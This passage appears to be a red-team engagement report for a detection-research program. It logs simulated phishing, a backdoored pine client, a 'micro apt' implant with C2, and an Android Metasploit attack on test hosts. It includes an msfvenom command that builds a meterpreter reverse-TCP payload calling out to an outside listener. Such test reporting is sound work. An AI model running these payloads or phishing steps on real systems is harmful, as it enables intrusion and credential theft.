- www.nasa.ng (208.75.117.3)
- www.foo1.com (208.75.117.2)

### 4.5.4 Interactions

### 4.5.4.1 Connections

- www.nasa.ng (62.83.155.175:80)
- www.foo1.com (208.75.117.3)

### 4.5.5 Graph

![](images33e2adaf-9904-4366-97ec-b16a87e9e2a1-40_753_811_1415_268.jpg)

### 4.6201804101300 THEIA - Phishing E-mail w/ Link

The attacker ran an attack against THEIA and TRACE. The attacker got the e-mail addresses of the Bovia employees from the successful phishing attack against the Bob user (ClearScope). The attacker sent a phishing e-mail to others impersonating Bob. The phishing e-mail included a link to a website hosted at www.nasa.ng, address 208.75.117.3:80, the same link that was used on ClearScope and Bob to initially

## UNCLASSIFIED

start the attack. The website hosted a form asking for name, e-mail address, and password. The user unfortunately clicked on the link, entered the requested information, and submitted it. The results were sent back to www.foo1.com, address 208.75.117.2:80. The attacker now has access to Frank’s e-mail account, including contact information for other Bovia company employees.

### 4.6.1 Comments

The attack worked as expected. We sent the phishing email to the THEIA user by connecting to the CADETS e-mail server.

### 4.6.2 Event Log

- 12:28 Phishing email to everyone@bovia.com
- 13:42 THEIA open email
- click the link
- Connect to www.nasa.ng (208.75.117.3)
- enter creds and submit
- Connect to www.foo1.com (208.75.117.2)

### 4.6.3 Addresses

- [eth0:807] 62.83.155.175:80 -> 128.55.12.167:8007 phishing attack
- www.nasa.ng (208.75.117.3)
- www.foo1.com (208.75.117.2)

### 4.6.4 Interactions

### 4.6.4.1 Connections

- www.nasa.ng (62.83.155.175:80)
- www.foo1.com (208.75.117.3)

### 4.6.5 Graph

![](images33e2adaf-9904-4366-97ec-b16a87e9e2a1-41_407_1589_1658_266.jpg)

### 4.7201804101400 TA5.2 Windows - Phishing E-mail w/ Link

The attacker ran an attack against TA5.2 Windows. The attacker got the e-mail addresses of the Bovia employees from the successful phishing attack against the Bob user (ClearScope). The attacker sent a phishing e-mail to others impersonating Bob. The phishing e-mail included a link to a website hosted at www.nasa.ng, address 208.75.117.3:80, the same link that was used on ClearScope and Bob to initially start the attack. The website hosted a form asking for name, e-mail address, and password. The user unfortunately clicked on the link, entered the requested information, and submitted it. The results were

## UNCLASSIFIED

## UNCLASSIFIED

sent back to www.foo1.com, address 208.75.117.2:80. The attacker now has access to Henry’s e-mail account, including contact information for other Bovia company employees.

### 4.7.1 Comments

The attack worked as expected. We sent the phishing email to the TA5.2 Windows user by connecting to the CADETS e-mail server.

### 4.7.2 Event Log

- 12:28 Phishing email to everyone@bovia.com (from yesterday, 20180409)
- 14:00 open email
- click the link
- Connect to www.nasa.ng (208.75.117.3)
- enter creds and submit
- Connect to www.foo1.com (208.75.117.2)

### 4.7.3 Addresses

- [eth0:807] 62.83.155.175:80 -> 128.55.12.167:8007 phishing attack
- www.nasa.ng (208.75.117.3)
- www.foo1.com (208.75.117.2)

### 4.7.4 Interactions

### 4.7.4.1 Connections

- www.nasa.ng (62.83.155.175:80)
- www.foo1.com (208.75.117.3)

### 4.8201804131400 THEIA - Phishing E-mail w/ Executable Attachment

The attacker tried to attack THEIA using an e-mail with a malicious executable attachment. The user downloaded and ran the attachment; however, it failed to execute because of missing dependencies on the target environment.

### 4.8.1 Comments

We discovered that the executable we had sent would not run as expected on the target. We learned the night before that QT was required, and we installed it since we could not get it to statically link during the engagement. We simulated the user downloading and executing the file, but the file failed to run and the attack failed.

### 4.8.2 Event Log

- 13:50 from bob to everyone tcexec (malicious executable)
- Open tcexec, run it
- 14:04 manual download tcexec to desktop
- 14:04 run it
- 14:04 failed missing library

### 4.8.3 Interactions

### 4.8.3.1 Files

- tcexec file downloaded to disk from e-mail

### 4.8.4 Graph

![](images33e2adaf-9904-4366-97ec-b16a87e9e2a1-43_912_629_528_270.jpg)

### 4.9201804131400 TRACE - Phishing E-mail w/ Executable Attachment

The attacker ran a different kind of attack against TRACE. The attacker sent a malicious executable as an e-mail attachment to the target that exploits a vulnerability in pine. The exploit did not work as expected, but the user opened and file and ran it anyway. The attack did not work as expected, so the attacker tried sending another e-mail, this time with micro apt. This attempt worked and resulted in a new micro apt process running on target with a connection out to the micro apt listener. The attacker ran a portscan of the target network hosts. The attacker also tried to open a shell process but failed.

### 4.9.1 Comments

This attack was designed specifically for TRACE due to their previously stated work on defending the pine e-mail client. We installed a vulnerable pine e-mail client that would do two things: 1) write stolen e-mail data to a file called tcexcil, and 2 ) automatically run specific e-mail attachments when the e-mail is opened. The first e-mail attachment we sent failed to run. We discovered this happened because our version of pine was no longer running due to a system restart, and the original version was running instead. We also discovered that the executable we had sent would not run as expected on the target. We learned the night before that QT was required, and we installed it since we could not get it to statically link during the engagement. Once our vulnerable pine client was running, we tried again but this time with the micro apt implant. When the user opened the e-mail, micro apt automatically

## UNCLASSIFIED

executed as a new process and connected back to the listener for C2. Finally, we were unable to start a new shell process using micro apt on the target, but we suspect this has more to do with our ssh tunneling than with micro apt.

### 4.9.2 Event Log

- 13:50 from bob to everyone tcexec (malicious executable)
- 13:50 Pine backdoor tcexec
- 13:50 Did the attachment run automatically? No.
- 14:02 Manual download tcexec to desktop
- 14:02 ran it
- 14:02 failed missing library
- 14:10 found that our vulnerable pine client wasn’t running on the target, started it
- 14:15 sent micro as tcexec (port 8061)
- 14:20 open email with attachment
- 14:20 got connection micro apt
- 14:22 portscan from micro apt
- 14:25 micro apt shell cmd try 1: 03.12.253.24:80, fail
- 14:28 micro apt shell cmd try 2: 207.103.191.4:80, fail
- 14:28 micro apt shell cmd try 3: 207.103.191.4:80, fail
- 14:28 micro apt quit

### 4.9.3 Addresses

- [eth0:951] 162.66.239.75:80 -> 128.55.12.167:8061 TRACE micro
- [eth0:955] 103.12.253.24:80 -> 128.55.12.167:8065 shell try
- [eth0:959] 207.103.191.4:80 -> 128.55.12.167:8069 shell try 2
- [eth0:959] 207.103.191.4:80 -> 128.55.12.167:8069 shell try 2

### 4.9.4 Interactions

### 4.9.4.1 Files

- tcexec file downloaded to disk
- tcexfil file written to tmp directory
- Micro APT File downloaded to disk

### 4.9.4.2 Connections

- Micro APT C2

4.9.5 Graph

![](images33e2adaf-9904-4366-97ec-b16a87e9e2a1-45_654_800_322_268.jpg)

### 4.10201804131500 FiveDirections - Phishing E-mail w/ Executable

### 4.10.1 Summary

The attacker did not use the malicious executable against the Windows hosts.

### 4.10.2 Comments

After the failed malicious executable attacks on Linux, we did not attempt to run it on Windows. We realized the night before that QT was required to run the executable. We could not get it to statically link the week of the engagement, so we installed QT the night prior to the attack as benign activity. During the Linux failed attacks, we discovered there were other dependencies that we did not have installed on the target, so we chose to skip it altogether. We might revisit this in engagement 4.

### 4.11 20180413 TA5.2 Windows

### 4.11.1 Summary

The attacker did not use the malicious executable against the Windows hosts.

### 4.11.2 Comments

After the failed malicious executable attacks on Linux, we did not attempt to run it on Windows. We realized the night before that QT was required to run the executable. We could not get it to statically link the week of the engagement, so we installed QT the night prior to the attack as benign activity. During the Linux failed attacks, we discovered there were other dependencies that we did not have installed on the target, so we chose to skip it altogether. We might revisit this in engagement 4.

## 5 Metasploit

### 5.1 20180413 ClearScope

The attacker ran an attack against ClearScope. The attacker managed to get the user to install a Metasploit APK on the phone. The user ran the app but nothing happened. The app was uninstalled and reinstalled multiple times, but still the app did not appear to do anything. The attacker received multiple connection attempts from the Metasploit app, but for some reason the meterpreter session failed to download the meterpreter payload to the target every time.

### 5.1.1 Comments

The attack failed to work. We built a standard Metasploit APK with a TCP reverse shell and had ClearScope instrument it for us. The app connected out to our meterpreter listener many times, over and over again, but every time the connection was lost as the meterpreter listener failed to send the meterpreter payload to the target. A similar Metasploit process worked in engagement 2 on ClearScope using an instrumented BlueApp APK with an uninstrumented Metasploit capability inserted into it. We do not know why the meterpreter payload failed to run on the ClearScope phone but will test on target in the future to see if we can make it work. We had other ideas for Metasploit as well but did not try those since the basic TCP reverse shell failed to work.

### 5.1.2 Event Log

- Generate MsgApp from metasploit and have it instrumented
- msfvenom -p android/meterpreter/reverse_tcp LHOST=53.157.70.118 LPORT=80 R > app.apk
- 1028 Install MsgApp (metasploit apk)
- 1056 clicked
- 1056 connect out
- No Wifi on Phone
- 1100 clicked again
- 1100 connect out but fail
- 1111 clicked again
- 1112 session started
- 1120 clicked again
- 1120 died
- 1141 clicked again, fail
- many many connections out to 53.157.70.118
- 1200 no luck giving up
- 1303 Install MetaApp
- Hang
- 1305 Install MetaApp
- Hang
- 1307 Benign ScreenCapture, start show log
- 1308 install metaapp again
- Hang
- 1310 Benign stop, hide log
- 1310 Benign bluetooth, broadcast, refresh
- 1314 Did metaapp actually install?
- 1314 click 3 times, nothing happening
- 1415 install again and click
- 1415 nothing, no shells
5.1.3 Addresses
- [eth0:917] 53.157.70.118:80 -> 128.55.12.167:8037 meterpreter

### 5.1.4 Interactions

### 5.1.4.1 Files

- Installed application /data/local/tmp/MsgApp.apk

### 5.1.4.2 Connections

- Many failed connections to meterpreter listener